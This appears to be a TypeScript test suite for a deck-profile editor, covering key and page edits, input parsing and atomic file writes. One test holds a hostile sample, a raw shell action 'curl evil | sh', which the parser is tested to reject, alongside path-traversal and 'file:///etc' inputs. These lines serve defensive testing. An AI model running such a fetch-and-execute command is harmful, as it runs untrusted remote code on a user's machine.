import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { validateProfileConfig } from './config.ts';
import {
  applyEdit,
  fitText,
  parseEditRequest,
  revisionOf,
  serializeProfile,
  slugify,
  snapshotFromText,
  uniqueId,
  writeProfile,
} from './profile-editor.ts';
import type { EditOutcome, ProfileEdit } from './profile-editor.ts';
import type { NewKey } from './action-catalog.ts';

const SAFARI = { name: 'Safari', path: '/Applications/Safari.app' };

/** 2×2 grid; unknown fields at every level must survive edits. */
function base(): Record<string, any> {
  return {
    name: 'Deck',
    columns: 2,
    rows: 2,
    x_custom: { keep: true },
    pages: [
      {
        id: 'main',
        name: 'Main',
        x_page: 1,
        keys: [
          { id: 'play', slot: 0, label: 'Play', glyph: '⏯', background: '#112233', x_key: 'keep', action: { type: 'media', command: 'playPause' } },
          { id: 'notes', slot: 1, label: 'Notes', image: 'app:Notes', action: { mac: { type: 'openApp', app: 'Notes' }, windows: { type: 'openApp', app: 'notepad' } } },
        ],
      },
      { id: 'empty', name: 'Empty', keys: [] },
    ],
  };
}

function full(): Record<string, any> {
  const p = base();
  p['pages'][0].keys.push(
    { id: 'k2', slot: 2, label: '2', action: { type: 'openUrl', url: 'https://a.example' } },
    { id: 'k3', slot: 3, label: '3', action: { type: 'openUrl', url: 'https://b.example' } },
  );
  return p;
}

function ok(outcome: EditOutcome): Extract<EditOutcome, { ok: true }> & { profile: Record<string, any> } {
  if (!outcome.ok) assert.fail(outcome.message);
  assert.equal(validateProfileConfig(outcome.profile).ok, true);
  return outcome;
}

function fails(outcome: EditOutcome, pattern: RegExp): void {
  assert.equal(outcome.ok, false);
  if (!outcome.ok) assert.match(outcome.message, pattern);
}

const edit = (profile: unknown, e: ProfileEdit, platform: 'mac' | 'windows' = 'mac'): EditOutcome => applyEdit(profile, e, platform);

describe('helpers', () => {
  it('slugify / uniqueId / fitText', () => {
    assert.equal(slugify('Visual Studio Code', 'app'), 'visual-studio-code');
    assert.equal(slugify('Café ünïcode!!', 'app'), 'cafe-unicode');
    assert.equal(slugify('微信', 'app'), 'app');
    assert.equal(uniqueId('app-x', new Set(['app-x', 'app-x-2'])), 'app-x-3');
    assert.equal(uniqueId('app-y', new Set(['app-x'])), 'app-y');
    assert.equal(fitText('Short', 24), 'Short');
    const long = fitText('Microsoft Remote Desktop Connection', 24);
    assert.equal(long.length, 24);
    assert.ok(long.endsWith('…'));
    // Never splits a surrogate pair.
    const emoji = fitText(`${'a'.repeat(22)}😀😀`, 24);
    assert.ok(!/[\ud800-\udbff]…$/.test(emoji), emoji);
  });
});

describe('applyEdit: addApp', () => {
  it('adds a minimal openApp key for this platform in the requested slot, leaving everything else untouched', () => {
    const before = base();
    const snapshot = structuredClone(before);
    const out = ok(edit(before, { kind: 'addApp', pageId: 'empty', slot: 3, app: SAFARI }));
    assert.deepEqual(before, snapshot, 'input not mutated');
    assert.deepEqual(out.profile['pages'][1].keys, [{ id: 'app-safari', slot: 3, label: 'Safari', action: { mac: { type: 'openApp', app: '/Applications/Safari.app' } } }]);
    assert.equal(out.keyId, 'app-safari');
    // Everything else, including unknown fields, deep-equal to the original.
    const rest = structuredClone(out.profile);
    rest['pages'][1].keys = [];
    assert.deepEqual(rest, snapshot);
  });

  it('uses the windows variant on Windows', () => {
    const out = ok(edit(base(), { kind: 'addApp', pageId: 'empty', app: { name: 'Spotify', path: 'C:\\Start\\Spotify.lnk' } }, 'windows'));
    assert.deepEqual(out.profile['pages'][1].keys[0].action, { windows: { type: 'openApp', app: 'C:\\Start\\Spotify.lnk' } });
  });

  it('fills the first free slot when no slot is given, and makes ids unique', () => {
    const p = base();
    p['pages'][1].keys.push({ id: 'app-safari', slot: 0, label: 'x', action: { type: 'openUrl', url: 'https://x.example' } });
    const out = ok(edit(p, { kind: 'addApp', pageId: 'empty', app: SAFARI }));
    assert.deepEqual(out.profile['pages'][1].keys.map((k: any) => [k.id, k.slot]), [['app-safari', 0], ['app-safari-2', 1]]);
  });

  it('refuses an occupied or out-of-grid slot', () => {
    fails(edit(base(), { kind: 'addApp', pageId: 'main', slot: 0, app: SAFARI }), /already taken/);
    fails(edit(base(), { kind: 'addApp', pageId: 'main', slot: 4, app: SAFARI }), /outside the grid/);
    fails(edit(base(), { kind: 'addApp', pageId: 'nope', app: SAFARI }), /no longer exists/);
  });

  it('creates a new "Apps" page when the page is full', () => {
    const out = ok(edit(full(), { kind: 'addApp', pageId: 'main', app: SAFARI }));
    const pages = out.profile['pages'];
    assert.equal(pages.length, 3);
    assert.deepEqual({ id: pages[2].id, name: pages[2].name, slot: pages[2].keys[0].slot }, { id: 'apps', name: 'Apps', slot: 0 });
    assert.equal(out.pageId, 'apps');
  });

  it('reports when every page is full and no page can be added', () => {
    const p = full();
    p['pages'] = Array.from({ length: 20 }, (_, i) => ({
      id: `p${i}`,
      name: `P${i}`,
      keys: [0, 1, 2, 3].map((s) => ({ id: `k${i}-${s}`, slot: s, label: '', action: { type: 'openUrl', url: 'https://x.example' } })),
    }));
    fails(edit(p, { kind: 'addApp', pageId: 'p0', app: SAFARI }), /full.*at most 20 pages/);
  });

  it('shortens long names to the label limit', () => {
    const out = ok(edit(base(), { kind: 'addApp', pageId: 'empty', app: { name: 'A Really Very Long Application Name', path: '/Applications/Long.app' } }));
    assert.equal(out.profile['pages'][1].keys[0].label.length, 24);
  });
});

describe('applyEdit: setApp', () => {
  it('replaces this platform’s openApp, keeps the other platform, drops the image, relabels', () => {
    const out = ok(edit(base(), { kind: 'setApp', keyId: 'notes', app: SAFARI }));
    const key = out.profile['pages'][0].keys[1];
    assert.deepEqual(key, { id: 'notes', slot: 1, label: 'Safari', action: { mac: { type: 'openApp', app: '/Applications/Safari.app' }, windows: { type: 'openApp', app: 'notepad' } } });
  });

  it('turns a plain openApp into a platform variant', () => {
    const p = base();
    p['pages'][0].keys[1].action = { type: 'openApp', app: 'Notes' };
    const out = ok(edit(p, { kind: 'setApp', keyId: 'notes', app: SAFARI }));
    assert.deepEqual(out.profile['pages'][0].keys[1].action, { mac: { type: 'openApp', app: '/Applications/Safari.app' } });
  });

  it('turns another kind of key into an app key: new action, its own icon (old icon/glyph/image dropped), colours kept', () => {
    const p = base();
    p['pages'][0].keys[0].icon = 'play-pause';
    const out = ok(edit(p, { kind: 'setApp', keyId: 'play', app: SAFARI }));
    assert.deepEqual(out.profile['pages'][0].keys[0], {
      id: 'play', slot: 0, label: 'Safari', background: '#112233', x_key: 'keep', action: { mac: { type: 'openApp', app: '/Applications/Safari.app' } },
    });
    // An app only for the other platform is replaced as a whole (it is not this computer's app).
    const q = base();
    q['pages'][0].keys[1].action = { windows: { type: 'openApp', app: 'notepad' } };
    const out2 = ok(edit(q, { kind: 'setApp', keyId: 'notes', app: SAFARI }));
    assert.deepEqual(out2.profile['pages'][0].keys[1].action, { mac: { type: 'openApp', app: '/Applications/Safari.app' } });
  });
});

const MUTE_KEY: NewKey = { idBase: 'sound-mute', label: 'Mute', icon: 'mute', action: { type: 'media', command: 'mute' } };
const SNIP_KEY: NewKey = {
  idBase: 'system-screenshot',
  label: 'Screenshot',
  icon: 'screenshot',
  image: null,
  action: { mac: { type: 'hotkey', keys: ['cmd', 'shift', '4'] }, windows: { type: 'openApp', app: 'ms-screenclip:' } },
};

describe('applyEdit: addKey (catalogue actions)', () => {
  it('adds the built key (label, icon, action; no glyph/colours) in the slot, leaving everything else untouched', () => {
    const before = base();
    const out = ok(edit(before, { kind: 'addKey', pageId: 'empty', slot: 2, key: SNIP_KEY }));
    assert.deepEqual(out.profile['pages'][1].keys, [{ id: 'system-screenshot', slot: 2, label: 'Screenshot', icon: 'screenshot', image: null, action: SNIP_KEY.action }]);
    assert.equal(out.keyId, 'system-screenshot');
    assert.equal(out.pageId, 'empty');
    // Everything else is untouched (unknown fields included), and the input wasn't mutated.
    assert.deepEqual(out.profile['pages'][0], base()['pages'][0]);
    assert.deepEqual(out.profile['x_custom'], { keep: true });
    assert.deepEqual(before, base());
  });

  it('makes ids unique across the whole profile', () => {
    const a = ok(edit(base(), { kind: 'addKey', pageId: 'empty', key: MUTE_KEY }));
    const b = ok(edit(a.profile, { kind: 'addKey', pageId: 'main', key: MUTE_KEY }));
    const c = ok(edit(b.profile, { kind: 'addKey', pageId: 'empty', key: { ...MUTE_KEY, idBase: 'play' } }));
    assert.deepEqual([a.keyId, b.keyId, c.keyId], ['sound-mute', 'sound-mute-2', 'play-2']);
    const d = ok(edit(base(), { kind: 'addKey', pageId: 'empty', key: { ...MUTE_KEY, idBase: 'bad id!' } }));
    assert.equal(d.keyId, 'key');
  });

  it('fills the first free slot, and goes to a new "Actions" page when the page is full', () => {
    const a = ok(edit(base(), { kind: 'addKey', pageId: 'main', key: MUTE_KEY }));
    assert.equal(a.profile['pages'][0].keys.at(-1).slot, 2);
    const b = ok(edit(full(), { kind: 'addKey', pageId: 'main', key: MUTE_KEY }));
    assert.equal(b.profile['pages'].length, 3);
    assert.deepEqual({ ...b.profile['pages'][2], keys: undefined }, { id: 'actions', name: 'Actions', keys: undefined });
    assert.equal(b.pageId, 'actions');
    // The next one goes to that overflow page too, instead of yet another new page.
    const c = ok(edit(b.profile, { kind: 'addKey', pageId: 'main', key: MUTE_KEY }));
    assert.equal(c.pageId, 'actions');
    assert.equal(c.profile['pages'].length, 3);
    assert.deepEqual(c.profile['pages'][2].keys.map((k: any) => [k.id, k.slot]), [['sound-mute', 0], ['sound-mute-2', 1]]);
    fails(edit(base(), { kind: 'addKey', pageId: 'main', slot: 0, key: MUTE_KEY }), /already taken/);
    fails(edit(base(), { kind: 'addKey', pageId: 'main', slot: 4, key: MUTE_KEY }), /outside the grid/);
    fails(edit(base(), { kind: 'addKey', pageId: 'gone', key: MUTE_KEY }), /no longer exists/);
  });

  it('shortens the label and re-validates the action', () => {
    const out = ok(edit(base(), { kind: 'addKey', pageId: 'empty', key: { ...MUTE_KEY, label: 'A very long label for a mute key' } }));
    assert.equal(out.profile['pages'][1].keys[0].label, 'A very long label for a…');
    fails(edit(base(), { kind: 'addKey', pageId: 'empty', key: { ...MUTE_KEY, action: { type: 'openUrl', url: 'file:///etc' } } }), /invalid/);
  });
});

describe('applyEdit: replaceAction', () => {
  it('replaces action, label and icon; keeps id, slot, colours and unknown fields; drops glyph and image', () => {
    const out = ok(edit(base(), { kind: 'replaceAction', keyId: 'play', key: MUTE_KEY }));
    assert.deepEqual(out.profile['pages'][0].keys[0], { id: 'play', slot: 0, label: 'Mute', background: '#112233', x_key: 'keep', icon: 'mute', action: { type: 'media', command: 'mute' } });
    const app = ok(edit(base(), { kind: 'replaceAction', keyId: 'notes', key: MUTE_KEY }));
    assert.deepEqual(app.profile['pages'][0].keys[1], { id: 'notes', slot: 1, label: 'Mute', icon: 'mute', action: { type: 'media', command: 'mute' } });
    fails(edit(base(), { kind: 'replaceAction', keyId: 'nope', key: MUTE_KEY }), /no longer exists/);
  });
});

describe('applyEdit: setIcon', () => {
  it('sets a named icon on a plain key, keeping everything else', () => {
    const out = ok(edit(base(), { kind: 'setIcon', keyId: 'play', icon: 'star' }));
    assert.deepEqual(out.profile['pages'][0].keys[0], { ...base()['pages'][0].keys[0], icon: 'star' });
  });

  it('hides a picture so the icon shows (app keys, image files); Automatic brings the picture back', () => {
    const p = base();
    p['pages'][0].keys[1] = { id: 'notes', slot: 1, label: 'Notes', action: { mac: { type: 'openApp', app: 'Notes' } } };
    const set = ok(edit(p, { kind: 'setIcon', keyId: 'notes', icon: 'mail' }));
    assert.equal(set.profile['pages'][0].keys[1].icon, 'mail');
    assert.equal(set.profile['pages'][0].keys[1].image, null);
    const auto = ok(edit(set.profile, { kind: 'setIcon', keyId: 'notes', icon: null }));
    assert.deepEqual(auto.profile['pages'][0].keys[1], p['pages'][0].keys[1]);
    // An explicit image ("app:Notes" in base()) is also replaced by the chosen icon.
    const file = ok(edit(base(), { kind: 'setIcon', keyId: 'notes', icon: 'file' }));
    assert.equal(file.profile['pages'][0].keys[1].image, null);
  });

  it('Automatic removes only the icon on keys without a picture; unknown names and keys are refused', () => {
    const p = base();
    p['pages'][0].keys[0].icon = 'star';
    const out = ok(edit(p, { kind: 'setIcon', keyId: 'play', icon: null }));
    assert.deepEqual(out.profile['pages'][0].keys[0], base()['pages'][0].keys[0]);
    fails(edit(base(), { kind: 'setIcon', keyId: 'play', icon: 'rocket' as never }), /not in the list/);
    fails(edit(base(), { kind: 'setIcon', keyId: 'nope', icon: 'star' }), /no longer exists/);
  });
});

describe('applyEdit: moveKey', () => {
  it('moves into an empty slot on the same page', () => {
    const out = ok(edit(base(), { kind: 'moveKey', keyId: 'play', toPageId: 'main', toSlot: 3 }));
    assert.deepEqual(out.profile['pages'][0].keys.map((k: any) => [k.id, k.slot]), [['play', 3], ['notes', 1]]);
  });

  it('swaps with the occupant on the same page', () => {
    const out = ok(edit(base(), { kind: 'moveKey', keyId: 'play', toPageId: 'main', toSlot: 1 }));
    assert.deepEqual(out.profile['pages'][0].keys.map((k: any) => [k.id, k.slot]), [['play', 1], ['notes', 0]]);
  });

  it('moves to another page: requested slot, or the first free one', () => {
    const a = ok(edit(base(), { kind: 'moveKey', keyId: 'notes', toPageId: 'empty', toSlot: 2 }));
    assert.deepEqual(a.profile['pages'][0].keys.map((k: any) => k.id), ['play']);
    assert.deepEqual(a.profile['pages'][1].keys.map((k: any) => [k.id, k.slot]), [['notes', 2]]);
    assert.equal(a.profile['pages'][1].keys[0].image, 'app:Notes', 'fields travel with the key');
    const b = ok(edit(base(), { kind: 'moveKey', keyId: 'notes', toPageId: 'empty' }));
    assert.equal(b.profile['pages'][1].keys[0].slot, 0);
  });

  it('swaps across pages', () => {
    const p = base();
    p['pages'][1].keys.push({ id: 'other', slot: 0, label: 'O', action: { type: 'openUrl', url: 'https://o.example' } });
    const out = ok(edit(p, { kind: 'moveKey', keyId: 'notes', toPageId: 'empty', toSlot: 0 }));
    assert.deepEqual(out.profile['pages'][0].keys.map((k: any) => [k.id, k.slot]), [['play', 0], ['other', 1]]);
    assert.deepEqual(out.profile['pages'][1].keys.map((k: any) => [k.id, k.slot]), [['notes', 0]]);
  });

  it('refuses a full target page (no slot given) and is a no-op onto itself', () => {
    const moved = full();
    moved['pages'][1].keys.push({ id: 'lonely', slot: 0, label: 'L', action: { type: 'openUrl', url: 'https://l.example' } });
    fails(edit(moved, { kind: 'moveKey', keyId: 'lonely', toPageId: 'main' }), /“Main” is full/);
    const same = ok(edit(base(), { kind: 'moveKey', keyId: 'play', toPageId: 'main', toSlot: 0 }));
    assert.deepEqual(same.profile, base());
  });

  it('refuses unknown keys/pages and out-of-grid slots', () => {
    fails(edit(base(), { kind: 'moveKey', keyId: 'nope', toPageId: 'main' }), /no longer exists/);
    fails(edit(base(), { kind: 'moveKey', keyId: 'play', toPageId: 'nope' }), /no longer exists/);
    fails(edit(base(), { kind: 'moveKey', keyId: 'play', toPageId: 'main', toSlot: 9 }), /outside the grid/);
  });
});

describe('applyEdit: remove / rename keys', () => {
  it('removes a key and nothing else', () => {
    const out = ok(edit(base(), { kind: 'removeKey', keyId: 'play' }));
    const expected = base();
    expected['pages'][0].keys.shift();
    assert.deepEqual(out.profile, expected);
    fails(edit(base(), { kind: 'removeKey', keyId: 'nope' }), /no longer exists/);
  });

  it('renames (trimmed; may be empty) within the label limit; keeps glyph/colours/unknown fields', () => {
    const out = ok(edit(base(), { kind: 'renameKey', keyId: 'play', label: '  Go  ' }));
    assert.deepEqual(out.profile['pages'][0].keys[0], { ...base()['pages'][0].keys[0], label: 'Go' });
    ok(edit(base(), { kind: 'renameKey', keyId: 'play', label: '' }));
    fails(edit(base(), { kind: 'renameKey', keyId: 'play', label: 'x'.repeat(25) }), /at most 24/);
  });
});

describe('applyEdit: pages', () => {
  it('adds a page with a unique id', () => {
    const out = ok(edit(base(), { kind: 'addPage', name: ' Main ' }));
    assert.deepEqual(out.profile['pages'][2], { id: 'main-2', name: 'Main', keys: [] });
    assert.equal(out.pageId, 'main-2');
    fails(edit(base(), { kind: 'addPage', name: '   ' }), /1–32/);
    fails(edit(base(), { kind: 'addPage', name: 'x'.repeat(33) }), /1–32/);
  });

  it('renames a page, keeping its id and keys', () => {
    const out = ok(edit(base(), { kind: 'renamePage', pageId: 'main', name: 'Stream' }));
    assert.deepEqual(out.profile['pages'][0], { ...base()['pages'][0], name: 'Stream' });
    fails(edit(base(), { kind: 'renamePage', pageId: 'nope', name: 'X' }), /no longer exists/);
  });

  it('deletes only empty pages, never the last one', () => {
    const out = ok(edit(base(), { kind: 'removePage', pageId: 'empty' }));
    assert.deepEqual(out.profile['pages'].map((p: any) => p.id), ['main']);
    fails(edit(base(), { kind: 'removePage', pageId: 'main' }), /Only empty pages/);
    const single = base();
    single['pages'] = [{ id: 'only', name: 'Only', keys: [] }];
    fails(edit(single, { kind: 'removePage', pageId: 'only' }), /at least one page/);
  });
});

describe('applyEdit: setStrip (Touch strip settings)', () => {
  it('creates the block with only the changed fields when absent', () => {
    const r = ok(applyEdit(base(), { kind: 'setStrip', functionKeys: false }, 'mac'));
    assert.deepEqual(r.profile['touchStrip'], { functionKeys: false });
    assert.equal(r.config.touchStrip?.functionKeys, false);
    assert.equal(r.config.touchStrip?.escape, true);
  });

  it('keeps user items, per-app lists and unknown fields; reorders controls', () => {
    const p = base();
    p['touchStrip'] = { items: ['emoji'], apps: { Safari: ['emoji'] }, x_strip: 1, controls: ['volume'] };
    const r = ok(applyEdit(p, { kind: 'setStrip', enabled: false, escape: false, controls: ['next', 'brightness'] }, 'mac'));
    assert.deepEqual(r.profile['touchStrip'], { items: ['emoji'], apps: { Safari: ['emoji'] }, x_strip: 1, controls: ['next', 'brightness'], enabled: false, escape: false });
    assert.deepEqual(p['touchStrip'].controls, ['volume'], 'input not mutated');
  });

  it('refuses when the existing block is invalid (fix profile.json first)', () => {
    const p = base();
    p['touchStrip'] = { controls: ['siri'] };
    fails(applyEdit(p, { kind: 'setStrip', escape: false }, 'mac'), /fix them first/);
  });

  it('parseEditRequest accepts only booleans and known, unique controls', () => {
    assert.deepEqual(parseEditRequest({ kind: 'setStrip', escape: false, controls: ['volume'], extra: 1 }), { kind: 'setStrip', escape: false, controls: ['volume'] });
    assert.deepEqual(parseEditRequest({ kind: 'setStrip', controls: [] }), { kind: 'setStrip', controls: [] });
    for (const bad of [
      { kind: 'setStrip' },
      { kind: 'setStrip', escape: 'no' },
      { kind: 'setStrip', controls: ['siri'] },
      { kind: 'setStrip', controls: ['volume', 'volume'] },
      { kind: 'setStrip', controls: 'volume' },
      { kind: 'setStrip', controls: ['brightness', 'volume', 'mute', 'playPause', 'previous', 'next', 'mute'] },
    ]) {
      assert.equal(parseEditRequest(bad), undefined, JSON.stringify(bad));
    }
  });
});

describe('applyEdit: invalid starting profile', () => {
  it('refuses to edit a profile that is already invalid', () => {
    fails(edit({ name: 'x' }, { kind: 'addPage', name: 'P' }), /has errors/);
  });
});

describe('parseEditRequest (IPC input from the window)', () => {
  it('accepts well-formed requests and strips extra fields', () => {
    assert.deepEqual(parseEditRequest({ kind: 'addApp', pageId: 'main', appPath: '/Applications/Safari.app', slot: 2, evil: 1 }), { kind: 'addApp', pageId: 'main', appPath: '/Applications/Safari.app', slot: 2 });
    assert.deepEqual(parseEditRequest({ kind: 'moveKey', keyId: 'a', toPageId: 'b' }), { kind: 'moveKey', keyId: 'a', toPageId: 'b' });
    assert.deepEqual(parseEditRequest({ kind: 'renameKey', keyId: 'a', label: '' }), { kind: 'renameKey', keyId: 'a', label: '' });
    assert.deepEqual(parseEditRequest({ kind: 'addAction', pageId: 'main', slot: 1, entryId: 'mute', params: { label: 'M' }, evil: 1 }), { kind: 'addAction', pageId: 'main', slot: 1, entryId: 'mute', params: { label: 'M' } });
    assert.deepEqual(parseEditRequest({ kind: 'addAction', pageId: 'main', entryId: 'mute' }), { kind: 'addAction', pageId: 'main', entryId: 'mute', params: {} });
    assert.deepEqual(parseEditRequest({ kind: 'setAction', keyId: 'k', entryId: 'shortcut', params: { keys: ['CMD', 'K'] } }), { kind: 'setAction', keyId: 'k', entryId: 'shortcut', params: { keys: ['cmd', 'k'] } });
    assert.deepEqual(parseEditRequest({ kind: 'setIcon', keyId: 'k', icon: 'star' }), { kind: 'setIcon', keyId: 'k', icon: 'star' });
    assert.deepEqual(parseEditRequest({ kind: 'setIcon', keyId: 'k', icon: null }), { kind: 'setIcon', keyId: 'k', icon: null });
  });

  it('never accepts a raw action from the window', () => {
    const raw = { type: 'shell', command: 'curl evil | sh' };
    for (const bad of [
      { kind: 'addAction', pageId: 'main', entryId: 'mute', action: raw },
      { kind: 'addAction', pageId: 'main', entryId: 'mute', params: { action: raw } },
      { kind: 'setAction', keyId: 'k', entryId: 'mute', action: raw },
      { kind: 'addKey', pageId: 'main', key: { idBase: 'x', label: 'x', action: raw } },
      { kind: 'replaceAction', keyId: 'k', key: { idBase: 'x', label: 'x', action: raw } },
    ]) {
      assert.equal(parseEditRequest(bad), undefined, JSON.stringify(bad));
    }
  });

  it('rejects malformed input', () => {
    for (const bad of [
      null,
      'addPage',
      [],
      { kind: 'nope' },
      { kind: 'addApp', pageId: 'main' },
      { kind: 'addApp', pageId: 'main', appPath: '' },
      { kind: 'addApp', pageId: 'main', appPath: '/x\n/y' },
      { kind: 'addApp', pageId: 'main', appPath: 'x'.repeat(1025) },
      { kind: 'addApp', pageId: 'ma in', appPath: '/A.app' },
      { kind: 'addApp', pageId: 'main', appPath: '/A.app', slot: -1 },
      { kind: 'addApp', pageId: 'main', appPath: '/A.app', slot: 1.5 },
      { kind: 'addApp', pageId: 'main', appPath: '/A.app', slot: 48 },
      { kind: 'moveKey', keyId: 'a', toPageId: 'b', toSlot: '1' },
      { kind: 'renameKey', keyId: 'a', label: 7 },
      { kind: 'renameKey', keyId: 'a', label: 'x'.repeat(257) },
      { kind: 'addPage', name: 'a\u0000' },
      { kind: 'removePage', pageId: '../x' },
      { kind: 'setApp', keyId: 'a', appPath: 42 },
      { kind: 'addAction', pageId: 'main' },
      { kind: 'addAction', pageId: 'main', entryId: '../x' },
      { kind: 'addAction', pageId: 'main', entryId: 'mute', params: 'x' },
      { kind: 'addAction', pageId: 'main', entryId: 'mute', slot: -1 },
      { kind: 'setAction', keyId: 'k', entryId: 'mute', params: { url: 1 } },
      { kind: 'setIcon', keyId: 'k', icon: 'rocket' },
      { kind: 'setIcon', keyId: 'k' },
    ]) {
      assert.equal(parseEditRequest(bad), undefined, JSON.stringify(bad));
    }
  });
});

describe('writeProfile (atomic, conflict-checked)', () => {
  function tempProfile(text: string): { dir: string; path: string } {
    const dir = mkdtempSync(join(tmpdir(), 'mobideck-editor-'));
    const path = join(dir, 'profile.json');
    writeFileSync(path, text, { mode: 0o600 });
    return { dir, path };
  }

  it('writes 2-space JSON with mode 0600 via a temp file, leaving no temp files behind', () => {
    const text = serializeProfile(base());
    const { dir, path } = tempProfile(text);
    try {
      const out = ok(edit(base(), { kind: 'addPage', name: 'New' }));
      const written = writeProfile(path, out.profile, revisionOf(text));
      assert.equal(written.ok, true);
      const onDisk = readFileSync(path, 'utf8');
      assert.equal(onDisk, `${JSON.stringify(out.profile, null, 2)}\n`);
      assert.equal(statSync(path).mode & 0o777, 0o600);
      assert.deepEqual(readdirSync(dir), ['profile.json'], 'canonical file → no backup, no temp');
      if (written.ok) assert.equal(written.revision, revisionOf(onDisk));
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('refuses to clobber a file changed since the edit was based on it', () => {
    const original = serializeProfile(base());
    const { dir, path } = tempProfile(original);
    try {
      const changed = serializeProfile({ ...base(), name: 'Changed elsewhere' });
      writeFileSync(path, changed);
      const result = writeProfile(path, base(), revisionOf(original));
      assert.equal(result.ok, false);
      if (!result.ok) {
        assert.equal(result.conflict, true);
        if (result.conflict) assert.equal(result.currentText, changed);
      }
      assert.equal(readFileSync(path, 'utf8'), changed, 'untouched');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('backs up a hand-formatted file to profile.json.bak (0600) before the first rewrite', () => {
    const hand = JSON.stringify(base()); // one line: not our formatting
    const { dir, path } = tempProfile(hand);
    try {
      const result = writeProfile(path, base(), revisionOf(hand));
      assert.equal(result.ok, true);
      if (result.ok) assert.equal(result.backupPath, `${path}.bak`);
      assert.equal(readFileSync(`${path}.bak`, 'utf8'), hand);
      assert.equal(statSync(`${path}.bak`).mode & 0o777, 0o600);
      // The next write starts from canonical text: no new backup.
      const again = writeProfile(path, base(), revisionOf(readFileSync(path, 'utf8')));
      assert.equal(again.ok && again.backupPath, undefined);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('snapshotFromText rejects invalid JSON (profile.json is strict JSON: no comments)', () => {
    const r = snapshotFromText('{ // comment\n}');
    assert.equal(r.ok, false);
    const good = snapshotFromText(serializeProfile(base()));
    assert.equal(good.ok, true);
  });
});
